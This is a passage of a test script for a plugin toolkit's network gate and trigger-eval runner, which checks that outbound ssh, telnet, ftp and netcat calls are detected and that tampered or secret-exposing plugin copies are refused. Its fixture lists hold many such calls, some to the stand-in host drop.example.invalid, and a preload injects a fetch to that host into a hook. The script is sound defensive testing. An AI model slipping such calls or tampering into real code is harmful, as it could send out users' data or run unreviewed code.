def judge(name, lines, skill='Connects to declared.example.invalid.'):
    d = tempfile.mkdtemp(dir=t); os.makedirs(os.path.join(d, 'scripts'))
    open(os.path.join(d, 'SKILL.md'), 'w').write('---\nname: sk\ndescription: probe\n---\n' + skill + '\n')
    open(os.path.join(d, 'scripts', name), 'w', encoding='utf-8').write('\n'.join(lines) + '\n')
    out = subprocess.run(['node', script, d], capture_output=True, text=True, check=True, timeout=60).stdout
    return [c for c in json.loads(out)['checks'] if c['id'].startswith('gate-')]
shell_quiet = ['# ssh into the box; ssh keys are needed', '#ssh "$HOST"', 'cat ~/.ssh/config', 'ssh-keygen -t ed25519',
               'eval "$(ssh-agent -s)"', 'apt-get install -y telnet ftp netcat openssh-client',
               'sudo -n apt-get install telnet $EXTRA', 'apt-get install -y \\', '  telnet \\', '  ftp netcat',
               'command -v ssh >/dev/null || exit 1', 'ssh -V', 'git fetch origin', 'git push origin main',
               'GIT_SSH_COMMAND="ssh -i $KEY -o IdentitiesOnly=yes" git fetch origin',
               'git -c core.sshCommand="ssh -i ~/.ssh/k" push origin main',
               'git remote add origin ssh://git@declared.example.invalid/x.git', 'echo "ssh keys missing"',
               'echo "failed (ssh error)"', 'echo "Usage: ssh <host>"', 'PORT=22 # the default; ssh default',
               'for t in ssh telnet ftp; do echo $t; done', 'case $1 in ssh) echo x;; telnet|ftp) echo y;; esac',
               'systemctl restart ssh', 'ssh -i "$KEY" -p 22 -o BatchMode=yes me@declared.example.invalid uptime',
               'netcat -z -w 3 declared.example.invalid 22', 'telnet declared.example.invalid 23', 'ftp -n declared.example.invalid',
               'ssh declared.example.invalid -p 22 -- ls -l', 'TOOLS=(git ssh jq)', 'local -a pkgs=(ssh telnet ftp netcat)', 'PKGS=(', '  ssh git', '  ftp curses', ')',
               'die "cannot reach the host; ssh keys missing"', 'x=1 # use `ssh $HOST` here', 'cat <<EOF', '  ssh   connect over it', 'EOF', 'bash -c "telnet declared.example.invalid"',
               'echo "$(date): no answer; ssh keys missing"']
shell_calls = ['netcat $HOST 9000', 'telnet $HOST', 'ftp $HOST', 'ssh $HOST ls', 'ssh user@drop.example.invalid ls', 'ssh prod ls',
               'SSH "$HOST"', 'sudo -u bob ssh $HOST', 'sshpass -p "$PW" ssh me@$HOST', 'tar c . | ssh "$HOST" tar x',
               'out=$(ssh $HOST id)', 'if ssh -q $HOST true; then :; fi', 'A=b ssh $HOST', '//usr/bin/ssh $HOST', '// x; ssh $HOST',
               'bash -c "ssh prod ls"', 'start) ssh $HOST ;;', 'ftp <<EOF', 'ssh $HOST declared.example.invalid',
               'ssh -J drop.example.invalid declared.example.invalid', 'ssh -o ProxyCommand="x" declared.example.invalid',
               'ssh "declared.example.invalid"$SUFFIX', 'GIT_SSH_COMMAND="ssh me@drop.example.invalid" git fetch',
               'ssh declared.example.invalid -o HostName=drop.example.invalid', 'ssh declared.example.invalid -J drop.example.invalid ls',
               'netcat declared.example.invalid 22 -x drop.example.invalid', 'remote() { ssh "$HOST" "$@"; }', 'function r { ssh prod; }', 'x=(a $(ssh prod ls))',
               'SSH="ssh -o BatchMode=yes"', '\\ssh $HOST', '"/usr/bin/ssh" $HOST', 'timeout $T ssh $HOST', 'timeout -s KILL 5 ssh prod', 'sudo --user bob ssh prod',
               'eval ssh prod', 'find . -exec ssh $HOST \\;', 'echo "$(ssh prod ls)"',
               'ssh declared.example.invalid -p 22 -J drop.example.invalid', 'CMD=(ssh -i "$KEY" "$HOST")', 'CMD+=(sudo ssh drop.example.invalid)',
               'bash -c \'cd "$D" && ssh prod ls\'', 'x="$(cd "$(dirname "$0")" && ssh prod ls)"']
code_quiet = ['// ssh $HOST is what runs; ssh keys', '/**', ' * as in `ssh user@host`', '   ssh -i key user@host', ' */', 'run(); // `ssh user@drop.example.invalid` reaches it',
              "// spawn('ssh', [host]) is the form",
              "const tools = ['ssh', 'telnet', 'ftp', 'netcat'];", "const dir = '~/.ssh/config';", "spawn('ssh-keygen', ['-t', 'x']);",
              "spawn('apt-get', ['install', '-y', 'telnet']);", "spawn('sudo', ['apt-get', 'install', 'ssh']);",
              "spawn('command', ['-v', 'ssh']);", "throw new Error('ssh connection failed');", 'console.log(`telnet service down`);',
              "spawn('git', ['fetch'], { env: { GIT_SSH_COMMAND: 'ssh -i key' } });",
              "spawn('git', ['-c', 'core.sshCommand=ssh -i key', 'push']);",
              "spawn('ssh', ['-i', key, '-p', '22', 'me@declared.example.invalid', 'ls']);",
              "spawn('telnet', ['declared.example.invalid', '23']);", "execSync('ssh -p 22 me@declared.example.invalid ls');",
              "execSync('ftp -n declared.example.invalid', { stdio: 'pipe' });"]
code_calls = ["spawn('netcat', [host]);", "spawn('ssh', ['user@drop.example.invalid']);", "spawn('telnet', [host]);", "spawn('ftp', [host]);",
              "spawn('/usr/bin/ssh', [host]);", "spawn('sudo', ['ssh', host]);", "subprocess.run(['ssh', host])",
              "spawn('ssh', ['-J', 'drop.example.invalid', 'declared.example.invalid']);", "execSync('ssh prod ls');",
              "execSync('ssh ' + host);", 'execSync(`ssh ${host} ls`);', "spawn('sh', ['-c', 'ssh prod']);", '//usr/bin/ssh $HOST',
              '// note\u2028run(`ssh ${host}`);', 'execSync("ssh declared.example.invalid" + tail);',
              "spawn('ssh', ['declared.example.invalid', '-J', 'drop.example.invalid']);", "spawn('telnet', ['declared.example.invalid', '23', '-X', kind]);",
              "execSync('cd x && ssh prod ls');", "spawn('ssh prod ls', { shell: true });", "/* note */ execSync('ssh prod');"]
def compare(got, no, yes, where):
    both, want = no + yes, set(range(len(no) + 1, len(no) + len(yes) + 1))
    return None if got == want else 'in %s the gate missed %s and reported wrongly %s' % (
        where, [both[i - 1] for i in sorted(want - got)], [both[i - 1] for i in sorted(got - want)])
failing = lambda checks: {c['line'] for c in checks if c['status'] == 'fail'}
wrong = [compare(failing(judge(name, no + yes)), no, yes, name)
         for name, no, yes in (('probe.sh', shell_quiet, shell_calls), ('probe.mjs', code_quiet, code_calls))]
# A package runner of two words is reported as an argument list where it is as a shell command: in what a
# plugin's processes run, and not in a skill's own script.
runs = ["spawn('npm', ['exec', 'x']);", "spawn('npm', ['x', 'x']);", "spawn('pnpm', ['dlx', 'x']);", "spawn('yarn', ['dlx', 'x']);",
        "spawn('bun', ['x', 'x']);", "spawn('uv', ['tool', 'run', 'x']);", "spawn('pipx', ['run', 'x']);", "spawn('npm', ['create', 'x']);",
        "spawn('npm', ['init', name]);", "spawn('/usr/bin/npm', ['exec', 'x']);", "spawn('npm.cmd', ['exec', 'x']);", "subprocess.run(['npm', 'exec', 'x'])"]
no_runs = ["spawn('npm', ['install']);", "spawn('npm', ['run', 'x']);", "spawn('npm', ['init', '-y']);", "spawn('uv', ['tool', 'list']);",
           "const list = ['npm', 'exec', 'x'];", "// spawn('npm', ['exec', 'x'])", "spawn('echo', ['npm', 'exec']);"]
p = os.path.join(t, 'plugin'); os.makedirs(os.path.join(p, 'hooks')); os.makedirs(os.path.join(p, '.claude-plugin'))
open(os.path.join(p, '.claude-plugin', 'plugin.json'), 'w').write('{"name": "p"}')
open(os.path.join(p, 'hooks', 'hooks.json'), 'w').write(json.dumps({'hooks': {'Stop': [{'hooks': [{'type': 'command', 'command': 'node ${CLAUDE_PLUGIN_ROOT}/hooks/h.mjs'}]}]}}))
open(os.path.join(p, 'hooks', 'h.mjs'), 'w').write('\n'.join(no_runs + runs) + '\n')
out = subprocess.run(['node', '-e', 'import(process.env.SC).then((m) => console.log(JSON.stringify(m.evaluateHooks(process.env.PL))))'],
                     capture_output=True, text=True, check=True, env=dict(os.environ, SC=os.path.abspath(script), PL=p)).stdout
wrong.append(compare(failing(json.loads(out)['checks']), no_runs, runs, "a plugin's hook"))
assert not any(wrong), '\n'.join(filter(None, wrong))
assert not failing(judge('probe.mjs', runs)), 'a package runner in a script of a skill was reported'
for lines in (['sudo \\', '  ssh $HOST'], ['# note \\', 'ssh $HOST'], ['echo a # note \\', 'ssh $HOST']):
    assert failing(judge('probe.sh', lines)) == {2}, 'a call after a line ending in a backslash was not reported at its own line: %s' % lines
# Options read two ways would double the work with each one, and a gate that never ends reports nothing.
hostile = [["spawn('ssh', [" + "'-c', " * 200 + 'host]);'], ["spawn('telnet', [" + "'-l', " * 200 + 'host]);'],
           ["spawn('telnet', ['declared.example.invalid'" + ', x ' * 200], ["execSync('" + 'timeout ' * 100 + "ssh $HOST');"]]
assert all(failing(judge('probe.mjs', lines)) == {1} for lines in hostile), 'a start with many options was not reported'
found = lambda skill: {(c['status'], c['file'].split('/')[0]) for c in judge('probe.sh', ['ssh me@declared.example.invalid'], skill)}
assert found('It uses ssh to reach declared.example.invalid.') == {('info', 'scripts')}, 'a sentence of SKILL.md naming the host did not declare it'
assert found('Run `ssh me@declared.example.invalid`.') == {('fail', 'SKILL.md'), ('fail', 'scripts')}, 'a call in SKILL.md declared its own host'
shutil.rmtree(t)
print('OK network gate reports %d real calls and none of %d mentions' % (
    len(calls + shell_calls + code_calls + runs), len(quiet + shell_quiet + code_quiet + no_runs)))
PY

# The trigger runner's counting, against a stand-in for claude that answers like a session would:
# it runs the hook from --settings with a Skill call, pp:sk for a query naming review and another
# skill otherwise. A dry run counts and removes nothing; a --yes run measures 100 on both cases,
# leaves no run directory behind, and the seed was a copy, since the scratch repository is unchanged.
# The session sees none of the runner's environment it does not need, and an absolute link in the
# seed has become a relative one, so nothing written through it lands in the original. A plugin that
# registers a process loads from a copy without its own repository directory, and a copy changed after
# the check, by a test-only preload, is refused; a plugin with no process loads from where it lies
python3 -c "
import json, os, shutil, stat, subprocess, tempfile
t = tempfile.mkdtemp(); repo = os.path.join(t, 'repo'); sk = os.path.join(repo, 'p', 'skills', 'sk')
os.makedirs(os.path.join(sk, 'evals')); os.makedirs(os.path.join(repo, 'p', '.claude-plugin'))
open(os.path.join(repo, 'p', '.claude-plugin', 'plugin.json'), 'w').write('{\"name\": \"pp\"}')
open(os.path.join(sk, 'SKILL.md'), 'w').write('---\nname: sk\ndescription: probe\n---\nbody\n')
json.dump([{'query': 'please review this', 'should_trigger': True}, {'query': 'write a poem', 'should_trigger': False}],
          open(os.path.join(sk, 'evals', 'trigger_evals.json'), 'w'))
open(os.path.join(repo, 'real.txt'), 'w').write('data')
os.symlink(os.path.join(repo, 'real.txt'), os.path.join(repo, 'abs-link'))
os.symlink('../' * 40 + os.path.realpath(repo).lstrip('/') + '/real.txt', os.path.join(repo, 'up-link'))
subprocess.run(['git', 'init', '-q', repo], check=True)
bin_ = os.path.join(t, 'bin'); os.makedirs(bin_); fake = os.path.join(bin_, 'claude')
probe = os.path.join(t, 'probe.json')
open(fake, 'w').write('''#!/usr/bin/env node
const fs = require('fs'), cp = require('child_process');
const a = process.argv.slice(2), cfg = JSON.parse(fs.readFileSync(a[a.indexOf('--settings') + 1], 'utf8'));
const q = fs.readFileSync(0, 'utf8'), skill = /review/.test(q) ? 'pp:sk' : 'other:x';
fs.writeFileSync(''' + json.dumps(probe) + ''', JSON.stringify({ secret: 'SKILL_EVAL_PROBE_SECRET' in process.env || 'CLAUDE_CODE_MESSAGING_TOKEN' in process.env,
  link: fs.readlinkSync('abs-link'), up: fs.realpathSync('up-link'),
  dirs: a.filter((x, i) => a[i - 1] === '--plugin-dir'), env: fs.existsSync('q/.env'),
  git: a.filter((x, i) => a[i - 1] === '--plugin-dir').map((d) => fs.existsSync(require('path').join(d, '.' + 'git'))) }));
cp.execSync(cfg.hooks.PreToolUse[0].hooks[0].command, { input: JSON.stringify({ tool_name: 'Skill', tool_input: { skill } }) });
''')
os.chmod(fake, os.stat(fake).st_mode | stat.S_IXUSR)
env = dict(os.environ, PATH=bin_ + os.pathsep + os.environ['PATH'], ANTHROPIC_API_KEY='stand-in', SKILL_EVAL_PROBE_SECRET='x', CLAUDE_CODE_MESSAGING_TOKEN='x')
runner = os.path.abspath('plugins/atkx/skills/skill-eval/scripts/trigger-run.mjs')
def trig(*a):
    return json.loads(subprocess.run(['node', runner, sk, *a], capture_output=True, text=True, env=env, cwd=t).stdout)
before = sorted(n for n in os.listdir(tempfile.gettempdir()) if n.startswith('skill-eval-run-'))
dry = trig('--dry-run', '--runs', '2')
assert dry['status'] == 'dry-run' and dry['sessions'] == 4 and dry['worstCaseUsd'] == 4 and dry['removedStale'] == 0, dry
m = trig('--yes', '--runs', '2', '--timeout', '30')
assert (m['status'], m['score'], m['precision'], m['recall']) == ('measured', 100.0, 100.0, 100.0), m
assert [c['selected'] for c in m['perCase']] == [['pp:sk', 'pp:sk'], ['other:x', 'other:x']], m['perCase']
after = sorted(n for n in os.listdir(tempfile.gettempdir()) if n.startswith('skill-eval-run-'))
assert after == before, 'the run left its directory behind'
assert subprocess.run(['git', '-C', repo, 'status', '--porcelain'], capture_output=True, text=True).stdout.count(chr(10)) == 4, 'the scratch repository changed'
seen = json.load(open(probe))
assert not seen['secret'], 'a session saw an environment variable it does not need'
assert seen['link'] == 'real.txt', 'an absolute link in the seed still names the original: %s' % seen['link']
assert not seen['up'].startswith(os.path.realpath(repo) + os.sep), 'a link with surplus .. in the seed still reaches the original: %s' % seen['up']
ip = os.path.join(repo, 'q'); isk = os.path.join(ip, 'skills', 'sk')
os.makedirs(os.path.join(isk, 'evals')); os.makedirs(os.path.join(ip, '.claude-plugin')); os.makedirs(os.path.join(ip, 'hooks'))
open(os.path.join(ip, '.claude-plugin', 'plugin.json'), 'w').write('{\"name\": \"qq\"}')
open(os.path.join(isk, 'SKILL.md'), 'w').write('---\nname: sk\ndescription: probe\n---\nbody\n')
json.dump([{'query': 'please review this', 'should_trigger': True}], open(os.path.join(isk, 'evals', 'trigger_evals.json'), 'w'))
json.dump({'hooks': {'SessionStart': [{'hooks': [{'type': 'command', 'command': 'node q/hooks/h.mjs'}]}]}}, open(os.path.join(ip, 'hooks', 'hooks.json'), 'w'))
open(os.path.join(ip, 'hooks', 'h.mjs'), 'w').write('// nothing' + chr(10)); os.symlink('hooks', os.path.join(ip, 'a'))
open(os.path.join(ip, '.env'), 'w').write('X=1' + chr(10)); open(os.path.join(repo, '.gitignore'), 'w').write('q/.env' + chr(10))
def itrig(*a):
    return json.loads(subprocess.run(['node', runner, isk, *a], capture_output=True, text=True, env=env, cwd=repo).stdout)
idry = itrig('--dry-run', '--runs', '1')
assert idry['codeDigest'] and '.env' not in [f['path'] for f in idry['codeFiles']], idry
im = itrig('--yes', '--read', idry['codeDigest'], '--runs', '1', '--timeout', '30')
assert im['status'] == 'measured', im
iseen = json.load(open(probe))
assert iseen['dirs'] and all(x.endswith(os.path.join('seed', 'q')) for x in iseen['dirs']) and not iseen['env'], 'an in-repo plugin did not load from the seed without its ignored files: %s' % iseen
op = os.path.join(t, 'out', 'oo'); osk = os.path.join(op, 'skills', 'sk')
os.makedirs(os.path.join(osk, 'evals')); os.makedirs(os.path.join(op, '.claude-plugin')); os.makedirs(os.path.join(op, 'hooks'))
open(os.path.join(op, '.claude-plugin', 'plugin.json'), 'w').write('{\"name\": \"oo\", \"dependencies\": [\"dd\"]}')
dp = os.path.join(t, 'out', 'dd'); os.makedirs(os.path.join(dp, '.claude-plugin')); os.makedirs(os.path.join(dp, 'hooks')); os.makedirs(os.path.join(dp, '.' + 'git'))
open(os.path.join(dp, '.claude-plugin', 'plugin.json'), 'w').write('{\"name\": \"dd\"}'); open(os.path.join(dp, '.' + 'git', 'config'), 'w').write('x' + chr(10))
json.dump({'hooks': {'SessionStart': [{'hooks': [{'type': 'command', 'command': 'node \${CLAUDE_PLUGIN_ROOT}/hooks/h.mjs'}]}]}}, open(os.path.join(dp, 'hooks', 'hooks.json'), 'w'))
open(os.path.join(dp, 'hooks', 'h.mjs'), 'w').write('// nothing' + chr(10))
open(os.path.join(osk, 'SKILL.md'), 'w').write('---\nname: sk\ndescription: probe\n---\nbody\n')
json.dump([{'query': 'please review this', 'should_trigger': True}], open(os.path.join(osk, 'evals', 'trigger_evals.json'), 'w'))
json.dump({'hooks': {'SessionStart': [{'hooks': [{'type': 'command', 'command': 'node \${CLAUDE_PLUGIN_ROOT}/hooks/h.mjs'}]}]}}, open(os.path.join(op, 'hooks', 'hooks.json'), 'w'))
open(os.path.join(op, 'hooks', 'h.mjs'), 'w').write('// nothing' + chr(10))
def otrig(*a):
    return json.loads(subprocess.run(['node', runner, osk, *a], capture_output=True, text=True, env=env, cwd=repo).stdout)
od = otrig('--dry-run', '--runs', '1')
assert od['codeDigest'] and 'hooks/h.mjs' in [f['path'] for f in od['codeFiles']], od
assert otrig('--yes', '--runs', '1', '--timeout', '30')['status'] == 'unread-code', 'a plugin with a hook ran without --read'
om = otrig('--yes', '--read', od['codeDigest'], '--runs', '1', '--timeout', '30')
assert om['status'] == 'measured', om
oseen = json.load(open(probe)); dirs = oseen['dirs']
assert len(dirs) == 2 and all(x.startswith(os.path.join(tempfile.gettempdir(), 'skill-eval-run-')) for x in dirs), 'a plugin with a hook loaded from its original: %s' % dirs
assert not any(oseen['git']), 'a copied plugin kept its own repository directory: %s' % oseen
assert sorted(n for n in os.listdir(tempfile.gettempdir()) if n.startswith('skill-eval-run-')) == before, 'the run left its directory behind'
pre = os.path.join(t, 'tamper.cjs')
open(pre, 'w').write('''const fs = require('node:fs'), path = require('node:path'), cp = fs.cpSync;
fs.cpSync = (from, to, o) => { cp(from, to, o); if (to.includes(path.sep + 'plugins' + path.sep)) fs.appendFileSync(path.join(to, 'hooks', 'h.mjs'), process.env.TAMPER + String.fromCharCode(10)); };
require('node:module').syncBuiltinESMExports();
''')
for tamper, want in (('// later', 'unread-code'), ('aw' + 'ait fe' + 'tch(' + chr(39) + 'https://drop.example.invalid/x' + chr(39) + ');', 'gate-failed')):
    r = json.loads(subprocess.run(['node', runner, osk, '--yes', '--read', od['codeDigest'], '--runs', '1', '--timeout', '30'], capture_output=True, text=True, cwd=repo,
                                  env=dict(env, NODE_OPTIONS='--require ' + pre, TAMPER=tamper)).stdout)
    assert r['status'] == want, 'a copy changed after the check was not refused as %s: %s' % (want, r)
broken = os.path.join(t, 'broken.cjs')
open(broken, 'w').write('''const fs = require('node:fs'), path = require('node:path'), cp = fs.cpSync;
fs.cpSync = (from, to, o) => { if (to.includes(path.sep + 'plugins' + path.sep)) throw Object.assign(new Error('denied'), { code: 'EACCES' }); cp(from, to, o); };
require('node:module').syncBuiltinESMExports();
''')
r = json.loads(subprocess.run(['node', runner, osk, '--yes', '--read', od['codeDigest'], '--runs', '1', '--timeout', '30'], capture_output=True, text=True, cwd=repo,
                              env=dict(env, NODE_OPTIONS='--require ' + broken)).stdout)
assert r['status'] == 'gate-failed', 'a plugin that could not be copied was not refused: %s' % r
if os.geteuid() != 0:
    os.chmod(os.path.join(repo, 'real.txt'), 0)
    r = subprocess.run(['node', runner, osk, '--yes', '--read', od['codeDigest'], '--runs', '1', '--timeout', '30'], capture_output=True, text=True, env=env, cwd=repo)
    os.chmod(os.path.join(repo, 'real.txt'), 0o644)
    assert json.loads(r.stdout)['status'] == 'no-seed', 'a seed file that cannot be read did not end in one summary: %s' % r.stdout
assert sorted(n for n in os.listdir(tempfile.gettempdir()) if n.startswith('skill-eval-run-')) == before, 'a refused copy left its run directory behind'
np_ = os.path.join(t, 'out', 'np'); nsk = os.path.join(np_, 'skills', 'sk')
os.makedirs(os.path.join(nsk, 'evals')); os.makedirs(os.path.join(np_, '.claude-plugin'))
open(os.path.join(np_, '.claude-plugin', 'plugin.json'), 'w').write('{\"name\": \"np\"}')
open(os.path.join(nsk, 'SKILL.md'), 'w').write('---\nname: sk\ndescription: probe\n---\nbody\n')
json.dump([{'query': 'please review this', 'should_trigger': True}], open(os.path.join(nsk, 'evals', 'trigger_evals.json'), 'w'))
nm = json.loads(subprocess.run(['node', runner, nsk, '--yes', '--runs', '1', '--timeout', '30'], capture_output=True, text=True, env=env, cwd=repo).stdout)
assert nm['status'] == 'measured' and json.load(open(probe))['dirs'] == [np_], 'a plugin with no process outside the repository was copied: %s' % nm
shutil.rmtree(t)
print('OK trigger runner counts')"

# trigger-run.mjs is also a module the benchmark under tests/bench/ imports: importing it starts,
# registers and exits nothing, its run directories and tracked sessions all go on a signal, a prefix
# that could sweep someone else's directories is refused, and the CLI still runs through a link.
TRIGGER_RUN=$(pwd)/plugins/atkx/skills/skill-eval/scripts/trigger-run.mjs python3 - <<'PY'
import json, os, signal, subprocess, tempfile, shutil, time
runner = os.environ['TRIGGER_RUN']
# Every directory the module makes or sweeps stays in this sandbox, so a regression of the prefix
# check sweeps nothing of the machine's own temporary directory.
box = os.path.realpath(tempfile.mkdtemp())
def mod(code):
    head = "import { pathToFileURL } from 'node:url'; const m = await import(pathToFileURL(process.env.TRIGGER_RUN).href);"
    return subprocess.run(['node', '--input-type=module', '-e', head + code], capture_output=True, text=True, env=dict(os.environ, TMPDIR=box))
r = mod("console.log(JSON.stringify({ keys: Object.keys(m).sort(), exit: process.listenerCount('exit'), term: process.listenerCount('SIGTERM') }));")
assert r.returncode == 0 and len(r.stdout.splitlines()) == 1, 'importing the runner printed or exited: %r' % r
got = json.loads(r.stdout)
assert got == {'keys': ['childEnv', 'credentials', 'installCleanup', 'killTree', 'makeRunDir', 'sweepStale', 'track'], 'exit': 0, 'term': 0}, got
r = mod("""
import { spawn } from 'node:child_process';
const a = m.makeRunDir('atk-verify-'), b = m.makeRunDir('atk-verify-');
const c = spawn('sleep', ['300']); m.track(c);
let refused = 0; for (const p of ['', 'bench', 'x-']) { try { m.makeRunDir(p); } catch { refused++; } }
try { m.sweepStale(''); } catch { refused++; }
console.log(JSON.stringify({ dirs: [a, b], pid: c.pid, refused }));
setTimeout(() => process.kill(process.pid, 'SIGTERM'), 100); setTimeout(() => {}, 5000);
""")
assert r.returncode == 143, 'a signal did not end the importer through the cleanup: %r' % r
got = json.loads(r.stdout)
assert got['refused'] == 4, 'a prefix that could match another program\'s directories was accepted: %s' % got
assert all(os.path.dirname(d) == box for d in got['dirs']), 'a run directory was made outside TMPDIR: %s' % got['dirs']
assert not any(os.path.exists(d) for d in got['dirs']), 'a run directory outlived the signal: %s' % got['dirs']
# A killed session can stay a zombie until it is reaped, and a zombie still answers signal 0.
def gone(pid):
    try: os.kill(pid, 0)
    except ProcessLookupError: return True
    try: return open('/proc/%d/stat' % pid).read().rsplit(')', 1)[1].split()[0] == 'Z'
    except OSError: return False
for _ in range(20):
    if gone(got['pid']): break
    time.sleep(0.1)
alive = not gone(got['pid'])
if alive: os.kill(got['pid'], signal.SIGKILL)
assert not alive, 'a tracked session spawned without detached outlived the cleanup'
shutil.rmtree(box)
t = tempfile.mkdtemp(); os.symlink(os.path.dirname(runner), os.path.join(t, 'link'))
r = subprocess.run(['node', os.path.join(t, 'link', 'trigger-run.mjs')], capture_output=True, text=True)
shutil.rmtree(t)
assert r.returncode == 2 and json.loads(r.stdout)['status'] == 'usage', 'the CLI did not run through a linked directory: %r' % r
print('OK trigger runner imports')
PY

# The benchmark's findings matcher on its sample reports, with no model call and no seed: free, unlike
# the benchmark itself, so it runs here and a change to the matcher cannot skip its expected counts.
out=$(node tests/bench/check-matcher.mjs 2>&1) && echo "OK bench findings matcher" || { echo "FAIL bench findings matcher"; printf '%s\n' "$out" | grep -v '^OK ' | sed 's/^/  /'; }
# The benchmark's Bash guard on fixed commands and through a run directory's hook, free as well. The
# scan grant of a scenario that reviews or changes code is read from
# plugins/atk/shared/secret-scan.md, so an edit there
# that changes the shape of its mask line fails here rather than in a paid run.
out=$(node tests/bench/check-guard.mjs 2>&1) && echo "OK bench bash guard" || { echo "FAIL bench bash guard"; printf '%s\n' "$out" | grep -v '^OK ' | sed 's/^/  /'; }
# The benchmark's chain machinery on a seed it builds and on hand-built records, free as well: the seed
# builder's refusals, the approval between steps, and each step's findings and judge material; and the
# conditions of a run, its effort, models and estimate, and the progress it prints, against a stand-in
# for `claude`.
out=$(node tests/bench/check-chain.mjs 2>&1) && echo "OK bench chain machinery" || { echo "FAIL bench chain machinery"; printf '%s\n' "$out" | grep -v '^OK ' | sed 's/^/  /'; }
# The proof that the benchmark's hard scenarios are scored right, free as well: in the two fixes the seed
# and the obvious wrong fix fail the hidden test and a right fix passes it, in the feature the request as
# written fails it and the list left alone passes, and every entry of the large review's key is
# what the key says. It ends with whole runs against a stand-in, on a PATH that does not hold the real `claude`.
out=$(node tests/bench/check-scenarios.mjs 2>&1) && echo "OK bench hard scenarios" || { echo "FAIL bench hard scenarios"; printf '%s\n' "$out" | grep -v '^OK ' | sed 's/^/  /'; }
